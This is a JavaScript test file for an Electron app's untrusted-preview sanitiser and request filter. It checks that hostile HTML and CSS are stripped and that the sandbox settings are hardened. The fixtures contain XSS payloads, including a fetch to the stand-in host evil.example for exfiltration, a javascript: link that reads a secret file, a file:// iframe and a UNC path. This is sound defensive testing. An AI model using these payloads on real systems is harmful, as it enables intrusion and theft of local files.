import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import {
  buildIsolatedPreviewDocument,
  getIsolatedPreviewWebPreferences,
  ISOLATED_PREVIEW_CSP,
  ISOLATED_PREVIEW_PARTITION,
  isAllowedIsolatedPreviewRequest,
} from '../../packages/core/src/isolated-preview-policy.ts';

const repoRoot = resolve(import.meta.dirname, '../..');

test('E4-4 untrusted-preview: bloquea acceso al host, scripts, eventos inline, red externa y rutas file/UNC', () => {
  const hostileHtml = `
    <main>
      <h1>Prueba segura</h1>
      <script>window.arconte.policy.grantPermission(); fetch("https://evil.example/steal");</script>
      <img src="https://evil.example/pixel.png" onerror="alert(1)" />
      <a href="javascript:require('fs').readFileSync('C:/secret')">Click</a>
      <iframe src="file:///C:/Windows/win.ini"></iframe>
      <p>\\\\attacker-host\\share\\ntlm</p>
    </main>
  `;
  const hostileCss = `
    @import url("https://evil.example/font.css");
    body { background: url("https://evil.example/bg.png"); color: #f1e6d4; }
    .x { width: expression(alert(1)); }
  `;

  const bundle = buildIsolatedPreviewDocument({
    title: 'Preview hostil',
    htmlBody: hostileHtml,
    css: hostileCss,
  });

  assert.ok(bundle.html.includes(ISOLATED_PREVIEW_CSP));
  assert.doesNotMatch(bundle.html, /<script\b/i);
  assert.doesNotMatch(bundle.html, /<iframe\b/i);
  assert.doesNotMatch(bundle.html, /\bonerror\s*=/i);
  assert.doesNotMatch(bundle.html, /javascript:/i);
  assert.doesNotMatch(bundle.html, /https:\/\/evil\.example/i);
  assert.doesNotMatch(bundle.html, /window\.arconte/i);
  assert.doesNotMatch(bundle.html, /\\\\attacker-host\\share/i);
  assert.doesNotMatch(bundle.html, /@import\s+url/i);
  assert.ok(bundle.blockedPatterns.includes('script-tag'));
  assert.ok(bundle.blockedPatterns.includes('embedded-frame'));
  assert.ok(bundle.blockedPatterns.includes('inline-event-handler'));
  assert.ok(bundle.blockedPatterns.includes('unsafe-uri-scheme'));
  assert.ok(bundle.blockedPatterns.includes('unc-path'));
  assert.ok(bundle.blockedPatterns.includes('css-import'));
  assert.ok(bundle.blockedPatterns.includes('css-external-url'));
});

test('E4-4 untrusted-preview: elimina cierres de estilo anidados y conserva CSS válido', () => {
  const validCss = 'body { color: #f1e6d4; }';
  const bundle = buildIsolatedPreviewDocument({
    title: 'Cierre CSS anidado',
    htmlBody: '<main>Vista previa</main>',
    css: `</sty</stylele>${validCss}`,
  });

  assert.ok(bundle.html.includes(`<style>\n${validCss}\n  </style>`));
  assert.equal(bundle.html.match(/<\/style/gi)?.length, 1);
  assert.ok(bundle.blockedPatterns.includes('style-close-tag'));
});

test('E4-4 untrusted-preview: filtro de peticiones permite solo data:text/html y data:image/* y deniega red y file://', () => {
  assert.equal(isAllowedIsolatedPreviewRequest('data:text/html;charset=utf-8,%3Ch1%3Eok%3C%2Fh1%3E'), true);
  assert.equal(isAllowedIsolatedPreviewRequest('data:image/png;base64,iVBORw0KGgo='), true);
  assert.equal(isAllowedIsolatedPreviewRequest('data:image/webp;base64,UklGRg=='), true);

  assert.equal(isAllowedIsolatedPreviewRequest('https://example.com/a.js'), false);
  assert.equal(isAllowedIsolatedPreviewRequest('http://127.0.0.1:8080/'), false);
  assert.equal(isAllowedIsolatedPreviewRequest('file:///C:/Users/secret.txt'), false);
  assert.equal(isAllowedIsolatedPreviewRequest('ws://127.0.0.1:9222/'), false);
  assert.equal(isAllowedIsolatedPreviewRequest('data:text/javascript;base64,YWxlcnQoMSk='), false);
  assert.equal(isAllowedIsolatedPreviewRequest('arconte://internal'), false);
});

test('E4-4 untrusted-preview: webPreferences y BrowserWindow aislada no exponen preload ni privilegios del host', () => {
  const prefs = getIsolatedPreviewWebPreferences();
  assert.equal(prefs.contextIsolation, true);
  assert.equal(prefs.nodeIntegration, false);
  assert.equal(prefs.sandbox, true);
  assert.equal(prefs.webSecurity, true);
  assert.equal(prefs.webviewTag, false);
  assert.equal(prefs.partition, ISOLATED_PREVIEW_PARTITION);
  assert.equal(prefs.partition.startsWith('persist:'), false);
  assert.equal('preload' in prefs, false);

  const mainSrc = readFileSync(join(repoRoot, 'apps/desktop/src/main/isolated-preview.ts'), 'utf8');
  assert.match(mainSrc, /contextIsolation:\s*true/);
  assert.match(mainSrc, /nodeIntegration:\s*false/);
  assert.match(mainSrc, /sandbox:\s*true/);
  assert.match(mainSrc, /setPermissionRequestHandler/);
  assert.match(mainSrc, /will-attach-webview/);
  assert.match(mainSrc, /will-navigate/);
  assert.match(mainSrc, /setWindowOpenHandler/);
  assert.doesNotMatch(mainSrc, /\bpreload\s*:/);
});
